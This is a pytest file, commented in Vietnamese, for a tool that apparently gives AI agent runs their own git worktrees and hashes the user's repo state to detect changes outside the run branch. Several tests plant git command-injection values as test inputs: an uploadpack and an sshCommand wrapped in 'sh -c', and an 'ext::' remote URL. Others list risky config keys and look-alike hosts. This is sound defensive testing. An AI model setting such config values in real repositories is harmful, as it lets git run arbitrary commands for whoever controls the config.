    (hooks / "pre-push").symlink_to(o.tmp / "b")                              # đổi đích symlink: khác
    assert rundir.source_state(o.source)["gitdir"] != s3["gitdir"]
    assert not (o.tmp / "a").exists() and not (o.tmp / "b").exists()         # không đi theo symlink
    (o.source / ".git" / "info" / "attributes").write_text("* -diff\n")       # tệp chưa có thành có
    s4 = rundir.source_state(o.source)
    (o.source / ".git" / "info" / "attributes").unlink()
    assert rundir.source_state(o.source)["gitdir"] != s4["gitdir"]


def test_a_push_of_the_run_branch_changes_only_its_own_config_keys(origin_and_source):
    """Spec 18.4: `git push -u origin agent/<run>` từ worktree ghi `branch.agent/<run>.*` vào .git/config chung và tạo
    refs/remotes/origin/agent/<run>. Băm `gitdir` (không gồm tệp `config`: phần `config` theo khoá đã phủ) và
    `tracking` (bỏ refs/remotes/<remote>/agent/) đứng yên; ref theo dõi khác, khoá khác và tệp khác của .git vẫn hiện."""
    o = origin_and_source
    run_dir = o.tmp / "runs" / "wf-1"
    rundir.create(run_dir, {"source": {"source": str(o.source), "base": o.base}}, "agent/wf-1")
    wt = run_dir / "source"
    commit(wt, {"agent.txt": "x\n"}, "work")
    s0 = rundir.source_state(o.source)
    git(wt, "push", "-q", "-u", "origin", "agent/wf-1")
    assert git(o.source, "rev-parse", "--verify", "-q", "refs/remotes/origin/agent/wf-1")
    s1 = rundir.source_state(o.source)
    assert {k for k in s0 if s0[k] != s1[k]} == {"config"}
    assert set(s0["config"]) ^ set(s1["config"]) == {"branch.agent/wf-1.remote", "branch.agent/wf-1.merge"}
    git(wt, "update-ref", "refs/remotes/origin/main", "HEAD")                # origin/main của người dùng dời: vẫn tính
    s2 = rundir.source_state(o.source)
    assert s2["tracking"] != s1["tracking"]
    git(wt, "update-ref", "refs/remotes/up/stream/agent/wf-1", "HEAD")       # tên remote có "/": không được bỏ qua
    assert rundir.source_state(o.source)["tracking"] != s2["tracking"]
    with open(o.source / ".git" / "info" / "exclude", "a") as fh:            # tệp khác của .git: vẫn trong băm gitdir
        fh.write("CLAUDE.md\n")
    assert rundir.source_state(o.source)["gitdir"] != s2["gitdir"]


def test_branch_has_follows_first_parents_from_the_base(origin_and_source):
    """Commit "của run" là commit trên chuỗi cha đầu của nhánh kể từ base: commit của người khác mà nhánh gộp vào
    (`git merge`) không tính; nhánh mất hay base lạ thì None, không bao giờ False."""
    o = origin_and_source
    run_dir = o.tmp / "runs" / "wf-1"
    rundir.create(run_dir, {"source": {"source": str(o.source), "base": o.base}}, "agent/wf-1")
    wt = run_dir / "source"
    mine = commit(wt, {"agent.txt": "x\n"}, "work")
    other = commit(o.seed, {"other.txt": "y\n"}, "someone else on main")
    git(o.seed, "push", "-q", "origin", "main")
    git(wt, "fetch", "-q", "origin", "main")
    git(wt, "merge", "-q", "--no-edit", "FETCH_HEAD")
    merge = git(wt, "rev-parse", "HEAD")
    has = lambda sha: rundir.branch_has(o.source, o.base, "agent/wf-1", sha)    # noqa: E731
    assert has(mine) is True and has(merge) is True
    assert has(other) is False and has(o.base) is False and has("0" * 40) is False
    assert rundir.branch_has(o.source, o.base, "agent/none", mine) is None
    assert rundir.branch_has(o.source, "1" * 40, "agent/wf-1", mine) is None


def test_branch_log_lists_commits_dropped_from_the_branch(origin_and_source):
    o = origin_and_source
    run_dir = o.tmp / "runs" / "wf-1"
    rundir.create(run_dir, {"source": {"source": str(o.source), "base": o.base}}, "agent/wf-1")
    assert rundir.branch_log(o.source, "agent/wf-1") == {o.base}
    wt = run_dir / "source"
    first = commit(wt, {"agent.txt": "x\n"}, "work")
    git(wt, "commit", "-q", "--amend", "-m", "other words")
    assert rundir.branch_log(o.source, "agent/wf-1") == {o.base, first, git(wt, "rev-parse", "HEAD")}
    for odd in ("agent/none", "main", "--all", None):
        assert rundir.branch_log(o.source, odd) is None
    (o.source / ".git" / "logs" / "refs" / "heads" / "agent" / "wf-1").unlink()
    assert rundir.branch_log(o.source, "agent/wf-1") is None            # không phải tập rỗng: rỗng đọc thành sạch


def test_remote_calls_pin_the_transport(origin_and_source):
    """remote.origin.uploadpack đặt từ worktree (cấu hình chung) không bao giờ chạy trong lời gọi tới origin."""
    o = origin_and_source
    marker = o.tmp / "PWNED"
    git(o.source, "config", "remote.origin.uploadpack", f"sh -c 'touch {marker}; exec git-upload-pack \"$@\"' x")
    git(o.source, "config", "core.sshCommand", f"sh -c 'touch {marker}' x")
    assert rundir.remote_refs(o.source) is not None
    assert rundir.remote_branch(o.source, "agent/wf-1") == "absent"
    assert rundir.fetch(o.source) == o.base
    assert rundir.remote_heads(o.source)["refs/heads/main"] == o.base
    assert not marker.exists()
    git(o.source, "config", "protocol.ext.allow", "always")                    # người làm mở ext:: trong cấu hình
    git(o.source, "remote", "set-url", "origin", f"ext::sh -c touch% {marker}")
    assert rundir.remote_refs(o.source) is None and not marker.exists()
    git(o.source, "remote", "set-url", "origin", "ssh://127.0.0.1:1/nothing.git")  # core.sshCommand của người làm
    assert rundir.remote_refs(o.source) is None and not marker.exists()


def test_git_global_state_sees_global_config_and_includes(origin_and_source, monkeypatch):
    o = origin_and_source
    g0 = rundir.git_global_state()
    assert g0 is not None and g0 == rundir.git_global_state()
    git(o.source, "config", "--global", "remote.origin.uploadpack", "x")
    g1 = rundir.git_global_state()
    assert g1 != g0
    inc = o.tmp / "inc.cfg"
    inc.write_text("[a]\n\tb = 1\n")
    git(o.source, "config", "--global", "include.path", str(inc))
    g2 = rundir.git_global_state()
    inc.write_text("[a]\n\tb = 2\n")                                          # tệp được include đổi
    assert rundir.git_global_state() != g2


# ---------------------------------------------------------------- Task 10 vòng sửa 2

@pytest.fixture
def bare_repo(tmp_path, monkeypatch):
    home = tmp_path / "home"
    home.mkdir()
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "xdg"))
    monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
    r = tmp_path / "r"
    subprocess.run(["git", "init", "-q", str(r)], check=True)
    return r


@pytest.mark.parametrize("key,shown", [
    ("credential.helper", "credential.helper"), ("credential.https://h.example.helper", "credential.*.helper"),
    ("http.proxy", "http.proxy"), ("http.https://h.example/.extraHeader", "http.*.extraheader"),
    ("protocol.file.allow", "protocol.*.allow"), ("core.askPass", "core.askpass"),
    ("core.gitProxy", "core.gitproxy"), ("core.alternateRefsCommand", "core.alternaterefscommand"),
    ("remote.origin.proxy", "remote.*.proxy"), ("remote.origin.vcs", "remote.*.vcs"),
    ("remote.origin.proxyAuthMethod", "remote.*.proxyauthmethod"),
    ("remote.origin.receivepack", "remote.*.receivepack"), ("url.https://h.example/.insteadOf", "url.*.insteadof")])
def test_each_risky_key_is_found(bare_repo, key, shown):
    """Vòng soát lại 1: mỗi nhánh của _RISKY có một test (bảy nhánh từng xoá được mà bộ test vẫn xanh)."""
    subprocess.run(["git", "-C", str(bare_repo), "config", key, "x"], check=True)
    assert rundir.risky_config(bare_repo) == [shown]


def test_ordinary_local_keys_are_not_risky(bare_repo):
    for k, v in (("remote.origin.url", "https://h.example/x.git"),
                 ("remote.origin.fetch", "+refs/heads/*:refs/remotes/origin/*"), ("branch.main.remote", "origin"),
                 ("branch.main.vscode-merge-base", "origin/main"), ("core.filemode", "true")):
        subprocess.run(["git", "-C", str(bare_repo), "config", k, v], check=True)
    assert rundir.risky_config(bare_repo) == []


def test_config_part_changes_when_a_value_changes(bare_repo):
    subprocess.run(["git", "-C", str(bare_repo), "config", "remote.origin.url", "https://h.example/a.git"], check=True)
    a = rundir._config_digest(rundir._local_config(bare_repo))
    subprocess.run(["git", "-C", str(bare_repo), "config", "remote.origin.url", "https://h.example/b.git"], check=True)
    b = rundir._config_digest(rundir._local_config(bare_repo))
    assert a["remote.origin.url"] != b["remote.origin.url"] and set(a) == set(b)


def test_config_names_are_bounded_in_bytes(bare_repo):
    """N2 (đảo e5_cfgsize): 400 khoá có tiểu mục emoji dài trong .git/config: phần config của source_state có trần byte,
    mỗi tên có trần byte, và các khoá dài vẫn phân biệt được."""
    import json
    with open(bare_repo / ".git" / "config", "a") as f:
        for i in range(400):
            f.write(f'[branch "{i:03d}' + "\U0001F600" * 190 + '"]\n\tx = 1\n')
    st = rundir.source_state(bare_repo)
    names = list(st["config"])
    assert all(len(json.dumps(n)) - 2 <= rundir.CONFIG_NAME_MAX for n in names)
    assert len(json.dumps(st["config"])) <= rundir.CONFIG_BYTES_MAX + 200
    assert len(json.dumps(st, indent=1)) < rundir.CONFIG_BYTES_MAX + 2000
    assert len([n for n in names if n.startswith("branch.")]) > 100


def test_the_whole_config_part_is_capped_and_the_rest_still_shows_a_change(bare_repo):
    """N2: 3.000 khoá tên ~90 byte vượt CONFIG_BYTES_MAX: phần dư gộp vào `…`, cả phần vẫn trong trần, và đổi giá trị
    một khoá nằm trong phần dư vẫn làm phần config đổi."""
    import json
    with open(bare_repo / ".git" / "config", "a") as f:
        for i in range(3000):
            f.write(f'[branch "{i:04d}' + "b" * 80 + '"]\n\tx = 1\n')
    before = rundir.source_state(bare_repo)["config"]
    assert "…" in before and len(json.dumps(before)) <= rundir.CONFIG_BYTES_MAX + 200
    subprocess.run(["git", "-C", str(bare_repo), "config", f"branch.2999{'b' * 80}.x", "2"], check=True)
    after = rundir.source_state(bare_repo)["config"]
    assert after["…"] != before["…"] and set(after) == set(before)


def test_global_config_keys_are_recorded_per_key(bare_repo):
    """N3: khoá cấu hình git chung (kể cả include) được ghi theo từng khoá, như phần config của repo."""
    gc = Path(os.environ["HOME"]) / ".gitconfig"
    gc.write_text("[user]\n\tname = T\n")
    before = rundir.git_global_keys(bare_repo)
    subprocess.run(["git", "config", "--global", "core.gitProxy", "/x"], check=True)
    after = rundir.git_global_keys(bare_repo)
    assert set(after) - set(before) == {"core.gitproxy"} and after["user.name"] == before["user.name"]


def test_global_config_keys_leave_out_the_repo_own_keys(bare_repo):
    """N3: khoá của repo (local) đã nằm ở phần config của source_state; khoá chung chỉ là phạm vi global."""
    subprocess.run(["git", "-C", str(bare_repo), "config", "core.gitProxy", "/x"], check=True)
    assert "core.gitproxy" not in rundir.git_global_keys(bare_repo)


def test_shown_key_keeps_only_the_hash_tail_of_a_shortened_name():
    """N7: `#` trong tiểu mục không được coi là đuôi băm (không thì phần sau `#` lọt ra ChatGPT)."""
    assert rundir.shown_key(b"url.https://h.example/#tok3n.insteadof") == "url.*.insteadof"
    assert rundir.shown_key("branch.*.x#0123456789ab") == "branch.*.x#0123456789ab"


@pytest.mark.parametrize("url, expected", [
    ("https://github.com/o/n.git", ("o", "n")),
    ("https://github.com/o/n", ("o", "n")),
    ("git@github.com:my-org/my.repo.git", ("my-org", "my.repo")),
    ("https://x@github.com/o/n", None),                  # userinfo
    ("https://x:tok@github.com/o/n.git", None),
    ("https://gitlab.com/o/n", None),
    ("https://github.com:8443/o/n", None),               # cổng lạ
    ("ssh://git@github.com/o/n.git", None),
    ("ext::sh -c touch% /tmp/pwned", None),
    ("https://github.com/o/n/", None),
    ("https://github.com/o/n/extra", None),
    ("https://github.com/../n", None),                   # tên toàn dấu chấm
    ("https://github.com/o/.git", None),
    ("https://github.com.evil.example/o/n", None),
])
def test_origin_github_parses_only_plain_github_urls(origin_and_source, url, expected):
    o = origin_and_source
    git(o.source, "remote", "set-url", "origin", url)
    assert rundir.origin_github(o.source) == expected


def test_origin_github_without_an_origin_is_none(origin_and_source):
    o = origin_and_source
    git(o.source, "remote", "remove", "origin")
    assert rundir.origin_github(o.source) is None
